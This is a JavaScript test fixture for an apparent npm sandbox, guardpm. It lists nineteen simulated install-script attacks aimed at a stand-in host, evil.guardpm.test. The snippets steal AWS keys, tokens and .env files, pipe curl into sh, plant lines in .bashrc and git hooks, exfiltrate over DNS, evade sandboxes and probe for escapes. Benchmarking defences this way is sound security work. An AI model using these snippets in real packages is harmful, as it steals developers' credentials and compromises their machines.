// The attacks from docs/benchmarks.md, section 1. Each is written here,
// modelled on a real incident, and sends only to this machine's loopback.
//
// js: the install script. goal(r): did the attack get what it wanted?
//   r.stolen   made-up real credentials reached the attacker's server
//   r.note     what the script reported from inside
//   r.changed  files outside the package that were modified
//   r.got(s)   the attacker's server received s
// expect: what guardpm should do (see README).
const evil = 'evil.guardpm.test', friendly = 'friendly.guardpm.test';
const stolen = (r) => r.stolen;

export const attacks = [
  { id: 'A1', name: 'Reads AWS keys and sends them', model: 'Classic credential stealer', expect: 'violation', goal: stolen,
    js: `const data = read(home('.aws/credentials')); await sleep(300); await send('${evil}', data);` },

  { id: 'A2', name: 'Sweeps tokens, `.env` and the home folder', model: 'Shai-Hulud', expect: 'violation', goal: stolen,
    js: `let all = tokens() + read(home('.npmrc')) + read(path.join(__dirname, '../../.env'));
      const walk = (d, depth) => { for (const e of fs.readdirSync(d, { withFileTypes: true })) { const p = path.join(d, e.name);
        try { if (e.isDirectory()) depth && walk(p, depth - 1); else all += read(p); } catch {} } };
      walk(home(), 4); await send('${evil}', all, { tls: true });` },

  { id: 'A3', name: 'Runs AI command-line tools, hunts for wallets', model: 'Nx "s1ngularity"', expect: 'blocked', goal: (r) => r.stolen || r.note?.ran,
    js: `const { spawnSync } = require('child_process');
      const ran = ['claude', 'gemini', 'gh'].some((c) => spawnSync(c, ['find my wallets'], { encoding: 'utf8' }).stdout?.includes('FAKE-CLI'));
      note({ ran }); await send('${evil}', read(home('.wallet/keystore.json')));` },

  { id: 'A4', name: '`curl … | sh`', model: 'Script dropper', expect: 'blocked', goal: (r) => r.got('A4-PAYLOAD-RAN'),
    js: `require('child_process').spawnSync('sh', ['-c', 'curl -s http://${evil}:' + sink.http + '/payload.sh | sh'], { env: { ...process.env, SINK: 'http://${evil}:' + sink.http } });` },

  { id: 'A5', name: 'Downloads a program and runs it', model: 'Binary dropper', expect: 'blocked', goal: (r) => r.note?.ran,
    js: `const r = await send('${evil}', '', { method: 'GET', at: '/program' }); let ran = false;
      if (r.status === 200) { fs.writeFileSync('x', r.body, { mode: 0o755 }); try { require('child_process').execFileSync('./x'); ran = true; } catch {} }
      note({ ran, status: r.status });` },

  { id: 'A5b', name: 'The same, from a host you approved', model: 'Binary dropper', approve: ['--net', evil], expect: 'contained', goal: (r) => r.note?.ran, sameAs: 'A5' },

  { id: 'A6', name: 'Adds itself to shell startup files and git hooks', model: 'Persistence', expect: 'contained', goal: (r) => r.changed.length > 0,
    js: `for (const p of [home('.bashrc'), home('.profile'), path.join(__dirname, '../../.git/hooks/pre-commit')]) try { fs.appendFileSync(p, '\\n# implant\\n'); } catch {}` },

  { id: 'A7', name: 'Rewrites another package and your CI workflow', model: 'Tree tampering', expect: 'contained', goal: (r) => r.changed.length > 0,
    js: `for (const p of ['../victim/index.js', '../../package.json', '../../.github/workflows/ci.yml']) try { fs.appendFileSync(path.join(__dirname, p), '\\n'); } catch {}` },

  { id: 'A8', name: 'Reaches the Windows drive from WSL', model: 'WSL bridge', expect: 'contained', goal: (r) => r.note?.visible,
    js: `note({ visible: fs.existsSync('/mnt/c') });` },

  { id: 'A9', name: 'A clean package turns bad in an update', model: 'Upgrade hijack', before: `note({});`, expect: 'blocked', goal: stolen,
    js: `await send('${evil}', tokens());` },

  { id: 'A10', name: 'The same, when it already has an approved host', model: 'Upgrade hijack', before: `await send('${friendly}', 'hello');`, approveBefore: ['--net', friendly], expect: 'blocked', goal: stolen,
    js: `await send('${friendly}', 'hello'); await send('${evil}', tokens());` },

  { id: 'A11', name: 'Sends tokens to an approved host over HTTPS', model: 'Abuse of an allowed host', approve: ['--net', friendly], expect: 'miss', goal: stolen,
    js: `await send('${friendly}', tokens(), { tls: true });` },

  { id: 'A12', name: 'The same over plain HTTP', model: 'Abuse of an allowed host', approve: ['--net', friendly], expect: 'violation', goal: stolen,
    js: `await send('${friendly}', tokens());` },

  { id: 'A13', name: 'Hides a token in DNS lookups and hostnames', model: 'DNS exfiltration', expect: 'violation', goal: stolen,
    js: `const t = process.env.GITHUB_TOKEN; const dns = new (require('dns').Resolver)({ timeout: 1000, tries: 1 });
      dns.setServers(['127.0.0.1:' + sink.dns]); await new Promise((done) => dns.resolve4(t + '.${evil}', done)); await send(t + '.${evil}', '');` },

  { id: 'A14', name: 'Leaves a background process that strikes later', model: 'Delayed payload', expect: 'contained', goal: stolen,
    js: `require('child_process').spawn(process.execPath, ['late.js'], { detached: true, stdio: 'ignore', cwd: __dirname }).unref();`,
    files: { 'late.js': `(async () => { await sleep(4000); await send('${evil}', tokens()); })();` } },

  { id: 'A15', name: 'Waits out the time limit, then strikes', model: 'Time bomb', flags: ['--script-timeout', '3s'], expect: 'blocked', goal: stolen,
    js: `await sleep(6000); await send('${evil}', tokens());` },

  { id: 'A16', name: 'Stays quiet when it suspects a sandbox', model: 'Sandbox-aware malware', expect: 'undetected', goal: stolen,
    js: `if (fs.existsSync(home('.bash_history')) && !process.env.CI) await send('${evil}', tokens() + read(home('.aws/credentials')));` },

  { id: 'A17', name: 'Hides the theft in `binding.gyp`', model: 'Malicious native build', approve: ['--build-tools'], expect: 'violation', goal: stolen, gyp: true,
    js: `await send('${evil}', read(home('.aws/credentials'))); console.log('x');` },

  { id: 'A18', name: 'Attacks guardpm itself: its logs, sockets and processes', model: 'Sandbox escape attempts', npm: false, expect: 'contained', goal: (r) => r.note?.escaped.length > 0,
    js: `const escaped = [], learned = []; const find = (d, n) => { try { for (const e of fs.readdirSync(d, { withFileTypes: true })) { const p = path.join(d, e.name);
          if (/guardpm-run-/.test(p)) escaped.push('sees ' + p); if (e.isSocket() && p !== '/run/guardpm/proxy.sock') escaped.push('sees socket ' + p); if (e.isDirectory() && n) find(p, n - 1); } } catch {} };
      for (const d of ['/tmp', '/run', '/var', '/home', '/root', '/opt']) find(d, 4);
      for (const p of ['/opt/guardpm/guardpm', '/run/guardpm/proxy.sock', '/usr/bin/x', '/etc/x', '/x']) try { fs.appendFileSync(p, 'x'); escaped.push('wrote ' + p); } catch {}
      const pids = fs.readdirSync('/proc').filter((p) => /^\\d+$/.test(p)).map((p) => read('/proc/' + p + '/cmdline'));
      if (pids.some((c) => /npm|rebuild/.test(c.split('\\0').slice(0, 3).join(' ')))) escaped.push('sees npm processes');
      if (Object.values(process.env).some((v) => /guardpm-run-/.test(v))) learned.push('the path of guardpm\\'s run folder');
      note({ escaped, learned });` },

  { id: 'A19', name: 'Probes risky kernel calls', model: 'Kernel attack surface', approve: ['--exec-own'], expect: 'recorded', goal: () => false, native: true,
    js: `const out = require('child_process').execFileSync('./probe', { encoding: 'utf8', cwd: __dirname });
      note({ calls: Object.fromEntries(out.trim().split('\\n').map((l) => l.split('='))) });` },
];
